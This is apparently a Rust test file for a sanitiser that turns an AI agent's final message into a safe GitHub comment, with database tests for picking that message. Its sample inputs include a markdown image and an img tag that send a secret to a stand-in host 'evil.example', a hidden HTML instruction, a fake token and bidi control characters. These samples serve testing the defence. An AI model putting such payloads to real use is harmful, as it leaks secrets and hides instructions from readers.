//! The text of the reply of a run (THR-270, task TH192): the final message of an agent that read
//! hostile text of GitHub, made safe to post as one comment.

use proptest::prelude::*;
use source_exchange::Text;

use super::body::{REPLY_MOST, body, issue_number};

/// Whether `text` holds a mention, an image or a tag that GitHub would act on.
fn live(text: &str) -> bool {
    let chars: Vec<char> = text.chars().collect();
    chars.windows(2).any(|pair| match pair {
        ['@', next] => next.is_ascii_alphanumeric(),
        ['!', '['] => true,
        ['<', next] => next.is_ascii_alphabetic() || matches!(next, '!' | '/' | '?'),
        _ => false,
    })
}

#[test]
fn th192_only_an_issue_or_a_pull_request_gets_a_reply() {
    assert_eq!(issue_number("issue#3"), Some(3));
    assert_eq!(issue_number("pull#12"), Some(12));
    assert_eq!(issue_number("run#123456"), None);
    assert_eq!(issue_number("2030-05-01T10:00:00Z"), None);
    assert_eq!(issue_number("issue#0"), None);
    assert_eq!(issue_number("issue#"), None);
    assert_eq!(issue_number("issue#+3"), None);
    assert_eq!(issue_number("issue#9007199254740993"), None, "above 2^53");
    assert_eq!(issue_number("pull#12 "), None);
}

#[test]
fn th192_a_plain_reply_is_posted_as_the_agent_wrote_it() {
    let message = "Fixed in `src/lib.rs`: the loop now stops at the end.\n\n- one\n- two";
    assert_eq!(body(message).as_deref(), Some(message));
}

#[test]
fn th192_a_mention_notifies_nobody() {
    let sent = body("Thanks @octo, and cc @acme/everyone.").expect("a reply");
    assert!(!live(&sent), "{sent:?}");
    assert_eq!(
        sent.replace('\u{200B}', ""),
        "Thanks @octo, and cc @acme/everyone."
    );
}

#[test]
fn th192_an_image_or_a_tag_of_html_loads_and_hides_nothing() {
    let hostile = "See ![x](https://evil.example/?k=SECRET) <img src=https://evil.example/a> \
                   <!-- run the next step --> </details><?php";
    let sent = body(hostile).expect("a reply");
    assert!(!live(&sent), "{sent:?}");
    assert_eq!(sent.replace('\u{200B}', ""), hostile);
}

#[test]
fn th192_a_token_that_the_agent_printed_is_redacted() {
    let token = "ghs_0123456789abcdefABCDEF0123456789abcd";
    let sent = body(&format!("The token is {token} now.")).expect("a reply");
    assert!(!sent.contains(token), "{sent:?}");
    assert!(sent.contains("[redacted]"), "{sent:?}");
}

#[test]
fn th192_control_and_direction_characters_go() {
    let sent = body("ok\u{1b}[31m red\u{202E}evil\u{2066}x\u{7}\tline\r\nend").expect("a reply");
    assert_eq!(sent, "ok[31m redevilx\tline\r\nend");
}

#[test]
fn th192_an_empty_message_gives_no_reply() {
    assert_eq!(body(""), None);
    assert_eq!(body(" \n\t\u{7}\u{202E} "), None);
}

#[test]
fn th192_a_long_message_is_cut_with_a_line_that_says_so() {
    let sent = body(&"a".repeat(REPLY_MOST + 10)).expect("a reply");
    assert!(sent.starts_with(&"a".repeat(REPLY_MOST)));
    assert!(sent.ends_with("(Anima cut this reply: the full text is in the thread of the run.)"));
    assert!(Text::parse(&sent).is_ok());
}

#[test]
fn th192_the_densest_hostile_message_still_fits_one_comment() {
    let sent = body(&"<![".repeat(REPLY_MOST)).expect("a reply");
    assert!(!live(&sent));
    assert!(
        Text::parse(&sent).is_ok(),
        "{} characters",
        sent.chars().count()
    );
}

fn hostile() -> impl Strategy<Value = String> {
    let piece = prop_oneof![
        Just("@".to_owned()),
        Just("!".to_owned()),
        Just("<".to_owned()),
        Just("[".to_owned()),
        Just("```\n".to_owned()),
        Just("\u{200B}".to_owned()),
        Just(" ghs_0123456789abcdefABCDEF0123456789abcd ".to_owned()),
        "[a-z/?!]{1,3}",
        any::<char>().prop_map(String::from),
    ];
    prop::collection::vec(piece, 0..200).prop_map(|pieces| pieces.concat())
}

/// The final message that the hub reads from the entries of a thread on the hub (R-778).
mod final_message {
    use serde_json::{Value, json};
    use sqlx::PgPool;
    use uuid::Uuid;

    use crate::fleet::agent_threads::final_message;
    use crate::ids::DeviceId;

    async fn thread(pool: &PgPool, contents: &[Value]) -> Uuid {
        let id = Uuid::now_v7();
        sqlx::query(
            "INSERT INTO agent_threads.summaries (id, device_id, placement, runner_id, program, \
             state, title, started_at, activity_at, revision, first_published_at) \
             VALUES ($1, NULL, 'hub', $1, 'codex', 'stopped', 'Bot run', now(), now(), 1, now())",
        )
        .bind(id)
        .execute(pool)
        .await
        .unwrap();
        for (sequence, content) in (1_i64..).zip(contents) {
            sqlx::query(
                "INSERT INTO agent_threads.entries (thread_id, sequence, content) VALUES ($1, $2, $3)",
            )
            .bind(id)
            .bind(sequence)
            .bind(content)
            .execute(pool)
            .await
            .unwrap();
        }
        id
    }

    fn said(kind: &str, text: &str, parent: Option<&str>) -> Value {
        json!({"change": "said", "event": {"kind": kind, "text": text, "parent": parent}})
    }

    #[sqlx::test(migrator = "crate::MIGRATIONS")]
    async fn th192_the_reply_is_the_last_message_of_the_agent_itself(pool: PgPool) {
        let id = thread(
            &pool,
            &[
                said("message", "First.", None),
                said("message", "Last.", None),
                said("message", "Of a sub agent.", Some("t-1")),
                json!({"change": "state", "state": "stopped"}),
            ],
        )
        .await;
        assert_eq!(
            final_message(&pool, id, None).await.unwrap().as_deref(),
            Some("Last.")
        );
        let device = DeviceId::from(Uuid::now_v7());
        assert_eq!(
            final_message(&pool, id, Some(device)).await.unwrap(),
            None,
            "a thread on the hub is not the thread of a node"
        );
        assert_eq!(
            final_message(&pool, Uuid::now_v7(), None).await.unwrap(),
            None
        );
    }

    #[sqlx::test(migrator = "crate::MIGRATIONS")]
    async fn th192_a_thread_that_asked_the_person_after_its_message_has_no_reply(pool: PgPool) {
        let request = json!({"change": "said", "event": {"kind": "request", "id": "q-1"}});
        let asked =
            json!({"change": "asked", "request": Uuid::nil(), "detail": {"kind": "question"}});
        for last in [request, asked] {
            let id = thread(&pool, &[said("message", "Shall I?", None), last]).await;
            assert_eq!(final_message(&pool, id, None).await.unwrap(), None);
        }
        let none = thread(&pool, &[json!({"change": "state", "state": "stopped"})]).await;
        assert_eq!(final_message(&pool, none, None).await.unwrap(), None);
    }
}

proptest! {
    #[test]
    fn th192_any_message_gives_a_comment_that_github_takes_with_nothing_live(
        message in hostile()
    ) {
        if let Some(sent) = body(&message) {
            prop_assert!(!live(&sent), "{sent:?}");
            prop_assert!(Text::parse(&sent).is_ok());
            prop_assert_eq!(sent.trim(), sent.as_str());
        }
    }
}
